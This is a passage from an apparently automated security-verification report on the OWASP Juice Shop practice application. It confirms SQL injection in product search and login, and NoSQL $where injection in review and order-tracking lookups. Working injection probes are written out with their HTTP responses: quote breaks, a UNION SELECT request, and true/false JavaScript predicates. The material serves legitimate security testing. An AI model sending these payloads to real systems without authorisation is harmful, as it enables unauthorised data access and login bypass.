**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **4** | `GET /rest/products/search?q=apple%27` | anonymous | 500, 994 bytes |
| **5** | `GET /rest/products/search?q=apple%27%27` | anonymous | 200, 30 bytes |
| **6** | `GET /rest/products/search?q=apple%22` | anonymous | 200, 30 bytes |
| **7** | `GET /rest/products/search?q=apple%22%22` | anonymous | 200, 30 bytes |
| **8** | `GET /rest/products/search?q=apple%60` | anonymous | 200, 30 bytes |
| **9** | `GET /rest/products/search?q=apple%60%60` | anonymous | 200, 30 bytes |
| **10** | `GET /rest/products/search?q=apple%27` | anonymous | 500, 994 bytes |
| **11** | `GET /rest/products/search?q=apple%27%27` | anonymous | 200, 30 bytes |
| **12** | `GET /rest/products/search?q=apple%22` | anonymous | 200, 30 bytes |
| **13** | `GET /rest/products/search?q=apple%22%22` | anonymous | 200, 30 bytes |
| **14** | `GET /rest/products/search?q=apple%60` | anonymous | 200, 30 bytes |
| **15** | `GET /rest/products/search?q=apple%60%60` | anonymous | 200, 30 bytes |
| 18 | `GET /rest/products/search?q=apple` | anonymous | 200, 1617 bytes |
| 19 | `GET /rest/products/search?q=%27+UNION+SELECT+NULL%2C%272acf97236eb7%27%7C%7C%2704a36fa30b…` | anonymous | 500, 982 bytes |

##### Evidence images

![Evidence image evidence/T-011-sql-injection-in-product-search-query-http-1.png](evidence/T-011-sql-injection-in-product-search-query-http-1.png)

![Evidence image evidence/T-011-sql-injection-in-product-search-query-http-2.png](evidence/T-011-sql-injection-in-product-search-query-http-2.png)

![Evidence image evidence/T-011-sql-injection-in-product-search-query-explanation-1.png](evidence/T-011-sql-injection-in-product-search-query-explanation-1.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-011-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the excerpt of step 4, whose answer is withheld or not kept; the excerpt of step 5, whose answer is withheld or not kept; the excerpt of step 10, whose answer is withheld or not kept; the excerpt of step 11, whose answer is withheld or not kept; mark 1, which is not in the URL-decoded request of step 4; mark 2, which is not in the URL-decoded request of step 5. After them follow, as the Verifier shows them, the steps the verdict also rests on that the test agent left out: 6, 7, 8, 9, 12, 13, 14, 15.

```text
Test agent's account: Anonymous attacker sends q=apple' (unbalanced quote) and the backend throws a 500 engine error, confirming the value is concatenated into SQL. A balanced quote pair in q returns 200, showing valid syntax passes normally; this delta proves SQL injection in /rest/products/search.
```

**Attack · step 4** · `GET /rest/products/search?q=apple%27` as anonymous → 500, 994 bytes

```text
Test agent: Syntax-breaking apostrophe sent in q
Verifier's observation: engine error
⟦HTTP/1.1 500 Internal Server Error⟧: Engine error only from unbalanced quote
```

```http
GET /rest/products/search?q=apple' HTTP/1.1

⟦HTTP/1.1 500 Internal Server Error⟧

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 5** · `GET /rest/products/search?q=apple%27%27` as anonymous → 200, 30 bytes

```text
Test agent: Balanced apostrophe pair sent in q
Verifier's observation: no engine error
```

```http
GET /rest/products/search?q=apple'' HTTP/1.1

HTTP/1.1 200 OK

[answer withheld from models; kept for the operator in the HAR file]
```

**Outcome · step 10** · `GET /rest/products/search?q=apple%27` as anonymous → 500, 994 bytes

```text
Test agent: Repeat confirms the engine error is reproducible
Verifier's observation: engine error
```

```http
GET /rest/products/search?q=apple' HTTP/1.1

HTTP/1.1 500 Internal Server Error

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 11** · `GET /rest/products/search?q=apple%27%27` as anonymous → 200, 30 bytes

```text
Test agent: Repeat confirms no error with valid syntax
Verifier's observation: no engine error
```

```http
GET /rest/products/search?q=apple'' HTTP/1.1

HTTP/1.1 200 OK

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 7** (balanced '"') · `GET /rest/products/search?q=apple%22%22` as anonymous → 200, 30 bytes

```text
input, decoded: apple""
engine error: no
```

```http
GET /rest/products/search?q=⟦apple%22%22⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Control · step 9** (balanced '`') · `GET /rest/products/search?q=apple%60%60` as anonymous → 200, 30 bytes

```text
input, decoded: apple``
engine error: no
```

```http
GET /rest/products/search?q=⟦apple%60%60⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Control · step 13** (balanced '"') · `GET /rest/products/search?q=apple%22%22` as anonymous → 200, 30 bytes

```text
input, decoded: apple""
engine error: no
```

```http
GET /rest/products/search?q=⟦apple%22%22⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Control · step 15** (balanced '`') · `GET /rest/products/search?q=apple%60%60` as anonymous → 200, 30 bytes

```text
input, decoded: apple``
engine error: no
```

```http
GET /rest/products/search?q=⟦apple%60%60⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Attack · step 6** (syntax break '"') · `GET /rest/products/search?q=apple%22` as anonymous → 200, 30 bytes

```text
input, decoded: apple"
engine error: no
```

```http
GET /rest/products/search?q=⟦apple%22⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Attack · step 8** (syntax break '`') · `GET /rest/products/search?q=apple%60` as anonymous → 200, 30 bytes

```text
input, decoded: apple`
engine error: no
```

```http
GET /rest/products/search?q=⟦apple%60⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Attack · step 12** (syntax break '"') · `GET /rest/products/search?q=apple%22` as anonymous → 200, 30 bytes

```text
input, decoded: apple"
engine error: no
```

```http
GET /rest/products/search?q=⟦apple%22⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Attack · step 14** (syntax break '`') · `GET /rest/products/search?q=apple%60` as anonymous → 200, 30 bytes

```text
input, decoded: apple`
engine error: no
```

```http
GET /rest/products/search?q=⟦apple%60⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/rest/products/search` as code.
- **Test** — Recorded 14 HTTP responses, including responses to syntax-breaking and balanced inputs.
- **Result** — A syntax break in the declared input raised a backend engine error that its balanced counterpart did not.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/products/search
Responses  baseline 200, 1617 B; crafted 500 · 200 · 500, 982 B

the agent said: "The Verifier's control-character probe on this input, run before the declared experiment (VER-054)"

experiment check: the controls stopped at step 19, where control 'true #1' got an engine error that is not a column-count error, so another column count cannot help and the remaining ones were not tried
```

</details>

Cross-run key `routes/search.ts|CWE-89` · files: `evidence/T-011-exchanges.json`, `evidence/T-011-poc.har`, `evidence/T-011-sql-injection-in-product-search-query-http-1.png`, `evidence/T-011-sql-injection-in-product-search-query-http-2.png`, `evidence/T-011-sql-injection-in-product-search-query-explanation-1.png` · [test details](#details-t-011)

<a id="t-009"></a>
#### 🟥 T-009 · SQL injection in login query allows authentication bypass — routes/login.ts:34

**Verified** · confidence medium · 🔴 Critical, unchanged

**What the test showed:** A syntax break in the declared input raised a backend engine error that its balanced counterpart did not.

**Limits:** 1 of 3 variants tested. Result based on variant variant-001. Only the cited requests are covered. Further effects such as a login bypass require separate proof.

[test details](#details-t-009)

##### 🟥 Variant variant-001

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🔴 Critical, unchanged | CWE-89 · injection | not-reviewed | 2026-12-22 16:46 UTC | [F-009](../assessment/appsec-assessment-juice-shop-standard.html#t-009) |

**What the test showed:** SQL injection through email, because only a syntax break in email makes the backend fail with an engine error.

- ✓ **Why this proves it:** Only the syntax break raised a backend engine error, its balanced counterpart did not, so the backend parses the input as code.
- ✓ **All steps:** balanced "'", steps 3, 9: no engine error; balanced '"', steps 5, 11: no engine error; balanced '`', steps 7, 13: no engine error; syntax break "'", steps 2, 8: engine error; syntax break '"', steps 4, 10: no engine error; syntax break '`', steps 6, 12: no engine error.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** cited requests only
- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **2** | `POST /rest/user/login` | anonymous | 500, 1449 bytes |
| **3** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **4** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **5** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **6** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **7** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **8** | `POST /rest/user/login` | anonymous | 500, 1449 bytes |
| **9** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **10** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **11** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **12** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **13** | `POST /rest/user/login` | anonymous | 401, 26 bytes |

##### Evidence images

![Evidence image evidence/T-009-7a02e42d88d013d4-sql-injection-in-login-query-allows-authentication-bypass-http-1.png](evidence/T-009-7a02e42d88d013d4-sql-injection-in-login-query-allows-authentication-bypass-http-1.png)

![Evidence image evidence/T-009-7a02e42d88d013d4-sql-injection-in-login-query-allows-authentication-bypass-http-2.png](evidence/T-009-7a02e42d88d013d4-sql-injection-in-login-query-allows-authentication-bypass-http-2.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-009-7a02e42d88d013d4-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record.

```text
Test agent's account: Sending an unbalanced single/double quote or backtick in the login email field causes the backend SQL engine to error (HTTP 500), while a balanced pair of the same character does not (HTTP 401). This confirms the email value is interpolated unescaped into the raw SQL query at routes/login.ts:34, the injection primitive an attacker would use to append an always-true condition and bypass authentica…
```

**Attack · step 2** · `POST /rest/user/login` as anonymous → 500, 1449 bytes

```text
Test agent: Unbalanced single quote in email causes a backend SQL error
Verifier's observation: engine error
```

```http
POST /rest/user/login HTTP/1.1

{"password":"vrf65b0d3db-wrongpass","email":"nonexistent-vrf65b0d3db@example.com'"}

HTTP/1.1 500 Internal Server Error

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 3** · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
Test agent: Balanced pair of single quotes in email returns normal 401, no error
Verifier's observation: no engine error
```

```http
POST /rest/user/login HTTP/1.1

{"password":"vrf65b0d3db-wrongpass","email":"nonexistent-vrf65b0d3db@example.com''"}

HTTP/1.1 401 Unauthorized

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 4** · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
Test agent: Unbalanced double quote does not break this dialect's string syntax
Verifier's observation: no engine error
```

```http
POST /rest/user/login HTTP/1.1

{"password":"vrf65b0d3db-wrongpass","email":"nonexistent-vrf65b0d3db@example.com\""}

HTTP/1.1 401 Unauthorized

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 5** · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
Test agent: Balanced double quotes return normal 401
Verifier's observation: no engine error
```

```http
POST /rest/user/login HTTP/1.1

{"password":"vrf65b0d3db-wrongpass","email":"nonexistent-vrf65b0d3db@example.com\"\""}

HTTP/1.1 401 Unauthorized

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 6** · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
Test agent: Unbalanced backtick does not break this dialect's string syntax
Verifier's observation: no engine error
```

```http
POST /rest/user/login HTTP/1.1

{"password":"vrf65b0d3db-wrongpass","email":"nonexistent-vrf65b0d3db@example.com`"}

HTTP/1.1 401 Unauthorized

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 7** · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
Test agent: Balanced backticks return normal 401
Verifier's observation: no engine error
```

```http
POST /rest/user/login HTTP/1.1

{"password":"vrf65b0d3db-wrongpass","email":"nonexistent-vrf65b0d3db@example.com``"}

HTTP/1.1 401 Unauthorized

[answer withheld from models; kept for the operator in the HAR file]
```

**Attack · step 8** · `POST /rest/user/login` as anonymous → 500, 1449 bytes

```text
Test agent: Repeat: unbalanced single quote again causes a backend SQL error
Verifier's observation: engine error
```

```http
POST /rest/user/login HTTP/1.1

{"password":"vrf65b0d3db-wrongpass","email":"nonexistent-vrf65b0d3db@example.com'"}

HTTP/1.1 500 Internal Server Error

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 9** · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
Test agent: Repeat: balanced single quotes return normal 401
Verifier's observation: no engine error
```

```http
POST /rest/user/login HTTP/1.1

{"password":"vrf65b0d3db-wrongpass","email":"nonexistent-vrf65b0d3db@example.com''"}

HTTP/1.1 401 Unauthorized

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 10** · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
Test agent: Repeat: unbalanced double quote, no error
Verifier's observation: no engine error
```

```http
POST /rest/user/login HTTP/1.1

{"password":"vrf65b0d3db-wrongpass","email":"nonexistent-vrf65b0d3db@example.com\""}

HTTP/1.1 401 Unauthorized

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 11** · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
Test agent: Repeat: balanced double quotes, no error
Verifier's observation: no engine error
```

```http
POST /rest/user/login HTTP/1.1

{"password":"vrf65b0d3db-wrongpass","email":"nonexistent-vrf65b0d3db@example.com\"\""}

HTTP/1.1 401 Unauthorized

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 12** · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
Test agent: Repeat: unbalanced backtick, no error
Verifier's observation: no engine error
```

```http
POST /rest/user/login HTTP/1.1

{"password":"vrf65b0d3db-wrongpass","email":"nonexistent-vrf65b0d3db@example.com`"}

HTTP/1.1 401 Unauthorized

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 13** · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
Test agent: Repeat: balanced backticks, no error
Verifier's observation: no engine error
```

```http
POST /rest/user/login HTTP/1.1

{"password":"vrf65b0d3db-wrongpass","email":"nonexistent-vrf65b0d3db@example.com``"}

HTTP/1.1 401 Unauthorized

[answer withheld from models; kept for the operator in the HAR file]
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/rest/user/login` as code.
- **Test** — Recorded 12 HTTP responses, including responses to syntax-breaking and balanced inputs.
- **Result** — A syntax break in the declared input raised a backend engine error that its balanced counterpart did not.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   POST /rest/user/login
Responses  crafted 500 · 401

the agent said: "The Verifier's control-character probe on this input, run before the declared experiment (VER-054)"
```

</details>

Cross-run key `routes/login.ts|CWE-89` · files: `evidence/T-009-7a02e42d88d013d4-exchanges.json`, `evidence/T-009-7a02e42d88d013d4-poc.har`, `evidence/T-009-7a02e42d88d013d4-sql-injection-in-login-query-allows-authentication-bypass…`, `evidence/T-009-7a02e42d88d013d4-sql-injection-in-login-query-allows-authentication-bypass…`

##### ▫ Variant variant-002

| Result | Severity | Weakness | In the assessment report |
| --- | --- | --- | --- |
| ▫ **Not tested** | 🔴 Critical, unchanged | CWE-89 · injection | [F-009](../assessment/appsec-assessment-juice-shop-standard.html#t-009) |

**Why not confirmed:** Not tested: the finding was already confirmed through variant-001.

Cross-run key `routes/login.ts|CWE-89`

##### ▫ Variant variant-003

| Result | Severity | Weakness | In the assessment report |
| --- | --- | --- | --- |
| ▫ **Not tested** | 🔴 Critical, unchanged | CWE-89 · injection | [F-009](../assessment/appsec-assessment-juice-shop-standard.html#t-009) |

**Why not confirmed:** Not tested: the finding was already confirmed through variant-001.

Cross-run key `routes/login.ts|CWE-89`

### NoSQL injection

<a id="t-041"></a>
#### 🟥 T-041 · NoSQL injection in product review lookup — routes/showProductReviews.ts:36

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🟠 High, unchanged | CWE-943 · injection | not-reviewed | 2026-12-22 16:47 UTC | [F-041](../assessment/appsec-assessment-juice-shop-standard.html#t-041) |

**What the test showed:** NoSQL injection through id, because a condition added to id changes what the database query returns.

- ✓ **Why this proves it:** A server that reads the input as a plain value gives a true and a false condition the same answer; here the answer followed whether the condition held. A slower answer alone never counts.
- ✓ **All steps:** baseline input, steps 11, 16: 2 entries; true condition, steps 12, 14, 17, 19: 2 entries; false condition, steps 13, 15, 18, 20: 0 entries. The Verifier generated the values at random.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** Only the cited requests are covered. Further effects such as a login bypass require separate proof.
- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 3 | `GET /rest/products/1/reviews` | anonymous | 200, 395 bytes |
| 4 | `GET /rest/products/1%27%20%26%26%20%28329629%3D%3D%3D329629%29%20%26%26%20%271%27%3D%3D%2…` | anonymous | 500, 2552 bytes |
| 7 | `GET /rest/products/1/reviews` | anonymous | 200, 395 bytes |
| 8 | `GET /rest/products/1%27%20%26%26%20%28154597%3D%3D%3D154597%29%20%26%26%20%27x%27%3D%3D%2…` | anonymous | 500, 2552 bytes |
| **11** | `GET /rest/products/1/reviews` | anonymous | 200, 395 bytes |
| **12** | `GET /rest/products/1%20%26%26%20%28115433%3D%3D%3D115433%29/reviews` | anonymous | 200, 395 bytes |
| **13** | `GET /rest/products/1%20%26%26%20%28115433%3D%3D%3D118175%29/reviews` | anonymous | 200, 30 bytes |
| **14** | `GET /rest/products/1%20%26%26%20%28118175%21%3D%3D115433%29/reviews` | anonymous | 200, 395 bytes |
| **15** | `GET /rest/products/1%20%26%26%20%28118175%21%3D%3D118175%29/reviews` | anonymous | 200, 30 bytes |
| **16** | `GET /rest/products/1/reviews` | anonymous | 200, 395 bytes |
| **17** | `GET /rest/products/1%20%26%26%20%28115433%3D%3D%3D115433%29/reviews` | anonymous | 200, 395 bytes |
| **18** | `GET /rest/products/1%20%26%26%20%28115433%3D%3D%3D118175%29/reviews` | anonymous | 200, 30 bytes |
| **19** | `GET /rest/products/1%20%26%26%20%28118175%21%3D%3D115433%29/reviews` | anonymous | 200, 395 bytes |
| **20** | `GET /rest/products/1%20%26%26%20%28118175%21%3D%3D118175%29/reviews` | anonymous | 200, 30 bytes |

##### Evidence images

![Evidence image evidence/T-041-4b2b7fd4636e3f3f-nosql-injection-in-product-review-lookup-http-1.png](evidence/T-041-4b2b7fd4636e3f3f-nosql-injection-in-product-review-lookup-http-1.png)

![Evidence image evidence/T-041-4b2b7fd4636e3f3f-nosql-injection-in-product-review-lookup-http-2.png](evidence/T-041-4b2b7fd4636e3f3f-nosql-injection-in-product-review-lookup-http-2.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-041-4b2b7fd4636e3f3f-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record.

```text
Test agent's account: The reviews lookup concatenates the id path parameter into a MongoDB $where JS predicate. Injecting a true boolean expression kept the normal reviews listed; a false boolean expression emptied the result set, proving arbitrary JS predicate injection into the query.
```

**Normal request · step 11** · `GET /rest/products/1/reviews` as anonymous → 200, 395 bytes

```text
Test agent: Baseline request with plain numeric id returns the product's reviews
```

```http
GET /rest/products/1/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"message":"One of my favorites!","author":"admin@juice-sh.op","product":1
```

**Attack · step 12** · `GET /rest/products/1%20%26%26%20%28115433%3D%3D%3D115433%29/reviews` as anonymous → 200, 395 bytes

```text
Test agent: Injected always-true predicate appended to id still returns the same reviews
⟦1 && (115433===115433)⟧: injected always-true JS predicate in id path segment
```

```http
GET /rest/products/⟦1 && (115433===115433)⟧/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"message":"One of my favorites!","author":"admin@juice-sh.op","product":1
```

**Outcome · step 13** · `GET /rest/products/1%20%26%26%20%28115433%3D%3D%3D118175%29/reviews` as anonymous → 200, 30 bytes

```text
Test agent: Injected always-false predicate appended to id empties the result, proving the predicate is evaluated server-side
⟦1 && (115433===118175)⟧: injected always-false JS predicate in id path segment
⟦"data":[]⟧: false predicate empties the reviews array, proving server-side evaluation of in…
```

```http
GET /rest/products/⟦1 && (115433===118175)⟧/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success",⟦"data":[]⟧}
```

**Control · step 14** · `GET /rest/products/1%20%26%26%20%28118175%21%3D%3D115433%29/reviews` as anonymous → 200, 395 bytes

```text
Test agent: Second true-predicate variant repeats the populated result
```

```http
GET /rest/products/1 && (118175!==115433)/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"message":"One of my favorites!","author":"admin@juice-sh.op","product":1
```

**Control · step 15** · `GET /rest/products/1%20%26%26%20%28118175%21%3D%3D118175%29/reviews` as anonymous → 200, 30 bytes

```text
Test agent: Second false-predicate variant repeats the empty result
```

```http
GET /rest/products/1 && (118175!==118175)/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Control · step 16** · `GET /rest/products/1/reviews` as anonymous → 200, 395 bytes

```text
Test agent: Repeat baseline (trial 2) matches trial 1
```

```http
GET /rest/products/1/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"message":"One of my favorites!","author":"admin@juice-sh.op","product":1
```

**Control · step 17** · `GET /rest/products/1%20%26%26%20%28115433%3D%3D%3D115433%29/reviews` as anonymous → 200, 395 bytes

```text
Test agent: Repeat true predicate (trial 2) matches trial 1
```

```http
GET /rest/products/1 && (115433===115433)/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"message":"One of my favorites!","author":"admin@juice-sh.op","product":1
```

**Control · step 18** · `GET /rest/products/1%20%26%26%20%28115433%3D%3D%3D118175%29/reviews` as anonymous → 200, 30 bytes

```text
Test agent: Repeat false predicate (trial 2) matches trial 1
```

```http
GET /rest/products/1 && (115433===118175)/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Control · step 19** · `GET /rest/products/1%20%26%26%20%28118175%21%3D%3D115433%29/reviews` as anonymous → 200, 395 bytes

```text
Test agent: Repeat second true-predicate variant (trial 2)
```

```http
GET /rest/products/1 && (118175!==115433)/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"message":"One of my favorites!","author":"admin@juice-sh.op","product":1
```

**Control · step 20** · `GET /rest/products/1%20%26%26%20%28118175%21%3D%3D118175%29/reviews` as anonymous → 200, 30 bytes

```text
Test agent: Repeat second false-predicate variant (trial 2)
```

```http
GET /rest/products/1 && (118175!==118175)/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/rest/products/{id}/reviews` as code.
- **Test** — Recorded 14 HTTP responses, including responses to true and false conditions.
- **Result** — The response followed the Verifier's fresh control values for the declared input.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/products/{id}/reviews
Template   1 && {{predicate}}
Responses  baseline 200, 395 B; crafted 500, 2552 B · 200, 395 B · 200, 30 B

the agent said: "The id path param is concatenated unsanitized into a $where JS predicate without surrounding quotes; true predicates return the reviews array populated while false predicates return it empty, compared against a stable numeric baseline."
```

</details>

Cross-run key `routes/showproductreviews.ts|CWE-943` · files: `evidence/T-041-4b2b7fd4636e3f3f-exchanges.json`, `evidence/T-041-4b2b7fd4636e3f3f-poc.har`, `evidence/T-041-4b2b7fd4636e3f3f-nosql-injection-in-product-review-lookup-http-1.png`, `evidence/T-041-4b2b7fd4636e3f3f-nosql-injection-in-product-review-lookup-http-2.png` · [test details](#details-t-041)

<a id="t-043"></a>
#### 🟥 T-043 · NoSQL $where injection in order tracking

**Verified** · confidence medium · 🟠 High, unchanged

**What the test showed:** The response followed the Verifier's fresh control values for the declared input.

**Limits:** 1 of 3 variants tested. Result based on variant variant-001. Only the cited requests are covered. Further effects such as a login bypass require separate proof.

[test details](#details-t-043)

##### 🟥 Variant variant-001

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🟠 High, unchanged | CWE-943 · injection | not-reviewed | 2026-12-22 16:49 UTC | [F-043](../assessment/appsec-assessment-juice-shop-standard.html#t-043) |

**What the test showed:** NoSQL injection through id, because a condition added to id changes what the database query returns.

- ✓ **Why this proves it:** A server that reads the input as a plain value gives a true and a false condition the same answer; here the answer followed whether the condition held. A slower answer alone never counts.
- ✓ **All steps:** baseline input, steps 18, 23: 8.96; true condition, steps 19, 21, 24, 26: 8.96; false condition, steps 20, 22, 25, 27: 200, a different answer. The Verifier generated the values at random.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** cited requests only
- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 3 | `GET /rest/track-order/nonexistent-order-id` | anonymous | 200, 64 bytes |
| 4 | `GET /rest/track-order/nonexistent-order-id%27%20%26%26%20%28801654%3D%3D%3D801654%29%20%2…` | anonymous | 200, 97 bytes |
| 5 | `GET /rest/track-order/nonexistent-order-id%27%20%26%26%20%28801654%3D%3D%3D803667%29%20%2…` | anonymous | 200, 97 bytes |
| 6 | `GET /rest/track-order/nonexistent-order-id%27%20%26%26%20%28803667%21%3D%3D801654%29%20%2…` | anonymous | 200, 97 bytes |
| 7 | `GET /rest/track-order/nonexistent-order-id%27%20%26%26%20%28803667%21%3D%3D803667%29%20%2…` | anonymous | 200, 97 bytes |
| 8 | `GET /rest/track-order/nonexistent-order-id` | anonymous | 200, 64 bytes |
| 9 | `GET /rest/track-order/nonexistent-order-id%27%20%26%26%20%28801654%3D%3D%3D801654%29%20%2…` | anonymous | 200, 97 bytes |
| 10 | `GET /rest/track-order/nonexistent-order-id%27%20%26%26%20%28801654%3D%3D%3D803667%29%20%2…` | anonymous | 200, 97 bytes |
| 11 | `GET /rest/track-order/nonexistent-order-id%27%20%26%26%20%28803667%21%3D%3D801654%29%20%2…` | anonymous | 200, 97 bytes |
| 12 | `GET /rest/track-order/nonexistent-order-id%27%20%26%26%20%28803667%21%3D%3D803667%29%20%2…` | anonymous | 200, 97 bytes |
| 15 | `GET /rest/order-history` | account-1 | 200, 30 bytes |
| 16 | `GET /rest/order-history` | admin-1 | 200, 594 bytes |
| **18** | `GET /rest/track-order/5267-6477814ca7bbf573` | anonymous | 200, 351 bytes |
| **19** | `GET /rest/track-order/5267-6477814ca7bbf573%27%20%26%26%20%28710203%3D%3D%3D710203%29%20%…` | anonymous | 200, 351 bytes |
| **20** | `GET /rest/track-order/5267-6477814ca7bbf573%27%20%26%26%20%28710203%3D%3D%3D718870%29%20%…` | anonymous | 200, 98 bytes |
| … | 7 more in the HAR file | | |

##### Evidence images

![Evidence image evidence/T-043-bbfcbf5c0cd37dac-nosql-where-injection-in-order-tracking-http-1.png](evidence/T-043-bbfcbf5c0cd37dac-nosql-where-injection-in-order-tracking-http-1.png)

![Evidence image evidence/T-043-bbfcbf5c0cd37dac-nosql-where-injection-in-order-tracking-http-2.png](evidence/T-043-bbfcbf5c0cd37dac-nosql-where-injection-in-order-tracking-http-2.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-043-bbfcbf5c0cd37dac-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record.

```text
Test agent's account: An attacker appends a boolean JavaScript predicate to the order id in GET /rest/track-order/:id. A true predicate returns the real stored order (including its totalPrice), while a false predicate returns no matching record and the server falls back to echoing the raw id as a synthetic orderId - proving the id is executed as JavaScript inside the $where clause rather than compared as a literal str…
```

**Normal request · step 18** · `GET /rest/track-order/5267-6477814ca7bbf573` as anonymous → 200, 351 bytes

```text
Test agent: Baseline request with the real order id
```

```http
GET /rest/track-order/5267-6477814ca7bbf573 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"5267-6477814ca7bbf573","email":"*dm*n@j**c*-sh.*p","totalPrice":8.96,"bonus":0,"products":[{"quantity":3,"name":"Apple Juice (1000ml)","price":1.99,"total":5.97,"bonus":0},{"quantity":1,"name":"Orange Juice (1000ml)","price":2.99,"total":2.99,"bonus":0}],"eta":"5","delivered":false,"_id":"hjtRD3sweSteZSFW4"}]}
```

**Attack · step 19** · `GET /rest/track-order/5267-6477814ca7bbf573%27%20%26%26%20%28710203%3D%3D%3D710203%29%20%…` as anonymous → 200, 351 bytes

```text
Test agent: Injected true predicate appended to the id
